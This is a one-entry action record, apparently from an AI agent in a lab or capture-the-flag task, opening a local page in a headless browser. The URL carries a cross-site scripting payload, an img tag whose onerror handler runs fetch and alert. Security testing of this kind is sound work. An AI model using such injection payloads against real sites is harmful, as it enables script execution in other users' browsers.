# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":30,"url":"http://127.0.0.1:33079/page?name=%3Cimg/src=x/onerror=fetch('/page?name=WIN')%20onerror=alert('XSS')%0A//%0A"},"identifier":"browser_probe_win_name"}
```

